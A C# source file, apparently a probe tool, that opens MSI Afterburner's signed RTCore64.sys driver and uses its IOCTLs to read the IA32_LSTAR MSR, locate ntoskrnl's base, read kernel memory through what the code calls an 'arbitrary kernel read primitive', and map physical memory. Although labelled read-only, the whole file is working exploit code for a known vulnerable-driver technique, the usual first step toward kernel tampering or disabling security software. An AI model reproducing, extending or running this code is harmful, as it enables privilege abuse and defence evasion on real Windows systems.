using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;

namespace CFESP
{
    /// <summary>
    /// Read-only probe for the already-loaded, MSI-signed RTCore64.sys (MSI Afterburner) device.
    /// It reads the IA32_LSTAR MSR, gets ntoskrnl's base from EnumDeviceDrivers, reads ntoskrnl
    /// bytes via IOCTL 0x80002048 and maps/unmaps a low physical page via IOCTL 0x80002040/44.
    /// Nothing is written anywhere.
    /// </summary>
    internal static class RtProbe
    {
        private const uint GENERIC_READ = 0x80000000;
        private const uint GENERIC_WRITE = 0x40000000;
        private const uint OPEN_EXISTING = 3;

        private const uint IOCTL_READ_MSR = 0x80002030;
        private const uint IOCTL_MAP_PHYSICAL_SYSTEM = 0x80002040;
        private const uint IOCTL_UNMAP_PHYSICAL_SYSTEM = 0x80002044;
        private const uint IOCTL_READ = 0x80002048;

        private static StreamWriter _log;
        private static IntPtr _rtRo = new IntPtr(-1);
        private static IntPtr _rtRw = new IntPtr(-1);
        private static IntPtr _memBuf;

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        private static extern IntPtr CreateFileW(string n, uint access, uint share, IntPtr sa, uint cd, uint flags, IntPtr tmpl);

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool DeviceIoControl(IntPtr h, uint code, IntPtr inBuf, int inSize, IntPtr outBuf, int outSize, out int bytesReturned, IntPtr overlapped);

        [DllImport("kernel32.dll")]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool CloseHandle(IntPtr h);

        [DllImport("psapi.dll", SetLastError = true)]
        private static extern bool EnumDeviceDrivers(IntPtr[] lpImageBase, uint cb, out uint lpcbNeeded);

        [DllImport("psapi.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        private static extern uint GetDeviceDriverBaseNameW(IntPtr imageBase, StringBuilder lpBaseName, int nSize);

        private static void L(string s)
        {
            try { _log.WriteLine(DateTime.Now.ToString("HH:mm:ss.fff") + " " + s); _log.Flush(); } catch { }
        }

        private static int Main(string[] args)
        {
            string path = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "rtprobe.log");
            try { _log = new StreamWriter(path, false, new UTF8Encoding(false)); _log.AutoFlush = true; } catch { return 1; }
            try { Run(); }
            catch (Exception ex) { L("EXCEPTION: " + ex); }
            finally
            {
                if (_memBuf != IntPtr.Zero) Marshal.FreeHGlobal(_memBuf);
                if (_rtRo != new IntPtr(-1) && _rtRo != IntPtr.Zero) CloseHandle(_rtRo);
                if (_rtRw != new IntPtr(-1) && _rtRw != IntPtr.Zero) CloseHandle(_rtRw);
                try { _log.Dispose(); } catch { }
            }
            return 0;
        }

        private static void Run()
        {
            L("rtprobe start elevated=" + IsElevated() + " pid=" + System.Diagnostics.Process.GetCurrentProcess().Id);
            _memBuf = Marshal.AllocHGlobal(0x40);

            _rtRo = CreateFileW("\\\\.\\RTCore64", GENERIC_READ, 0, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
            L("CreateFile(\\\\.\\RTCore64, GENERIC_READ) handle=0x" + _rtRo.ToInt64().ToString("X") + " err=" + Marshal.GetLastWin32Error());
            _rtRw = CreateFileW("\\\\.\\RTCore64", GENERIC_READ | GENERIC_WRITE, 0, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
            L("CreateFile(\\\\.\\RTCore64, GENERIC_READ|WRITE) handle=0x" + _rtRw.ToInt64().ToString("X") + " err=" + Marshal.GetLastWin32Error());
            IntPtr h = (_rtRw != new IntPtr(-1) && _rtRw != IntPtr.Zero) ? _rtRw : ((_rtRo != new IntPtr(-1) && _rtRo != IntPtr.Zero) ? _rtRo : IntPtr.Zero);
            if (h == IntPtr.Zero) { L("cannot open RTCore64"); return; }
            L("using handle=0x" + h.ToInt64().ToString("X"));

            // 1) IA32_LSTAR -> ntoskrnl KiSystemCall64 address, on both handles
            TryMsr(_rtRo, "RO", 0xC0000082);
            TryMsr(_rtRw, "RW", 0xC0000082);

            // 2) kernel base from EnumDeviceDrivers (PSAPI) - works for elevated callers
            ulong kbase = 0;
            try
            {
                uint needed;
                EnumDeviceDrivers(null, 0, out needed);
                int n = (int)(needed / (uint)IntPtr.Size) + 16;
                IntPtr[] bases = new IntPtr[n];
                if (EnumDeviceDrivers(bases, (uint)(n * IntPtr.Size), out needed))
                {
                    int cnt = (int)(needed / (uint)IntPtr.Size);
                    StringBuilder nm = new StringBuilder(260);
                    for (int i = 0; i < cnt && i < 12; i++)
                    {
                        nm.Length = 0;
                        GetDeviceDriverBaseNameW(bases[i], nm, nm.Capacity);
                        L("driver[" + i + "] base=0x" + bases[i].ToInt64().ToString("X") + " name=" + nm);
                        string s = nm.ToString().ToLowerInvariant();
                        if (kbase == 0 && (s.Contains("ntoskrnl") || s.Contains("ntkrnl"))) kbase = unchecked((ulong)bases[i].ToInt64());
                    }
                }
                else L("EnumDeviceDrivers failed err=" + Marshal.GetLastWin32Error());
            }
            catch (Exception ex) { L("EnumDeviceDrivers exception: " + ex.Message); }
            L("ntoskrnl base=0x" + kbase.ToString("X"));

            // 3) arbitrary kernel read primitive at ntoskrnl base
            if (kbase != 0)
            {
                uint w, e;
                bool ok = ReadValue(h, kbase, 2, out w);
                L("ReadValue(ntoskrnl+0, 2): ok=" + ok + " val=0x" + w.ToString("X") + " (expect 0x5A4D)");
                if (ReadValue(h, kbase + 0x3C, 4, out e))
                {
                    L("ntoskrnl+0x3C e_lfanew=0x" + e.ToString("X"));
                    uint sig;
                    bool ok2 = ReadValue(h, kbase + e, 4, out sig);
                    L("ReadValue(ntoskrnl+e_lfanew, 4): ok=" + ok2 + " val=0x" + sig.ToString("X") + " (expect 0x4550)");
                }
                L("ntoskrnl first 16 bytes: " + HexAt(h, kbase, 16));
            }

            // 4) map a low physical page in system space, read it through the read primitive, unmap
            IntPtr map = Marshal.AllocHGlobal(0x40);
            for (int i = 0; i < 0x40; i++) Marshal.WriteByte(map, i, 0);
            Marshal.WriteInt64(map, 0x00, 0x1000);   // baseAddress (physical)
            Marshal.WriteInt32(map, 0x10, 0x1000);   // numberOfBytes
            int br;
            bool mok = DeviceIoControl(h, IOCTL_MAP_PHYSICAL_SYSTEM, map, 0x30, map, 0x30, out br, IntPtr.Zero);
            int me = Marshal.GetLastWin32Error();
            ulong va = unchecked((ulong)Marshal.ReadInt64(map, 0x08));
            L("MapPhysicalSystem(0x1000, 0x1000): ok=" + mok + " err=" + me + " br=" + br + " va=0x" + va.ToString("X"));
            if (mok && va != 0)
            {
                uint v;
                bool ok2 = ReadValue(h, va, 4, out v);
                L("  ReadValue(mapped page, 4): ok=" + ok2 + " val=0x" + v.ToString("X"));
                for (int i = 0; i < 0x40; i++) Marshal.WriteByte(map, i, 0);
                Marshal.WriteInt64(map, 0x08, unchecked((long)va));
                Marshal.WriteInt32(map, 0x10, 0x1000);
                bool uok = DeviceIoControl(h, IOCTL_UNMAP_PHYSICAL_SYSTEM, map, 0x30, map, 0x30, out br, IntPtr.Zero);
                L("  UnmapPhysicalSystem: ok=" + uok + " err=" + Marshal.GetLastWin32Error());
            }
            Marshal.FreeHGlobal(map);
            L("rtprobe done");
        }

        private static void TryMsr(IntPtr h, string tag, uint reg)
        {
            if (h == new IntPtr(-1) || h == IntPtr.Zero) { L("MSR " + tag + ": no handle"); return; }
            for (int i = 0; i < 0x40; i++) Marshal.WriteByte(_memBuf, i, 0);
            Marshal.WriteInt32(_memBuf, 0, unchecked((int)reg));
            int br;
            bool ok = DeviceIoControl(h, IOCTL_READ_MSR, _memBuf, 12, _memBuf, 12, out br, IntPtr.Zero);
            int err = Marshal.GetLastWin32Error();
            uint hi = unchecked((uint)Marshal.ReadInt32(_memBuf, 4));
            uint lo = unchecked((uint)Marshal.ReadInt32(_memBuf, 8));
            L("MSR " + tag + " 0x" + reg.ToString("X") + ": ok=" + ok + " err=" + err + " br=" + br + " hi=0x" + hi.ToString("X") + " lo=0x" + lo.ToString("X"));
        }

        // Read up to 4 bytes from a kernel virtual address through RTCore64 IOCTL 0x80002048.
        private static bool ReadValue(IntPtr h, ulong addr, int size, out uint value)
        {
            value = 0;
            if (size != 1 && size != 2 && size != 4) return false;
            for (int i = 0; i < 0x40; i++) Marshal.WriteByte(_memBuf, i, 0);
            Marshal.WriteInt64(_memBuf, 0x08, unchecked((long)addr));
            Marshal.WriteInt32(_memBuf, 0x14, 0);
            Marshal.WriteInt32(_memBuf, 0x18, size);
            int br;
            bool ok = DeviceIoControl(h, IOCTL_READ, _memBuf, 0x30, _memBuf, 0x30, out br, IntPtr.Zero);
            int err = Marshal.GetLastWin32Error();
            value = unchecked((uint)Marshal.ReadInt32(_memBuf, 0x1C));
            if (!ok) { L("ReadValue(0x" + addr.ToString("X") + "," + size + ") ioctl failed err=" + err + " br=" + br); return false; }
            if (size == 1) value &= 0xFF;
            else if (size == 2) value &= 0xFFFF;
            return true;
        }

        private static string HexAt(IntPtr h, ulong addr, int len)
        {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < len; i++)
            {
                uint b;
                if (!ReadValue(h, addr + (ulong)i, 1, out b)) break;
                sb.Append(((byte)b).ToString("X2"));
            }
            return sb.ToString();
        }

        private static bool IsElevated()
        {
            try
            {
                using (System.Security.Principal.WindowsIdentity id = System.Security.Principal.WindowsIdentity.GetCurrent())
                    return new System.Security.Principal.WindowsPrincipal(id).IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
            }
            catch { return false; }
        }
    }
}
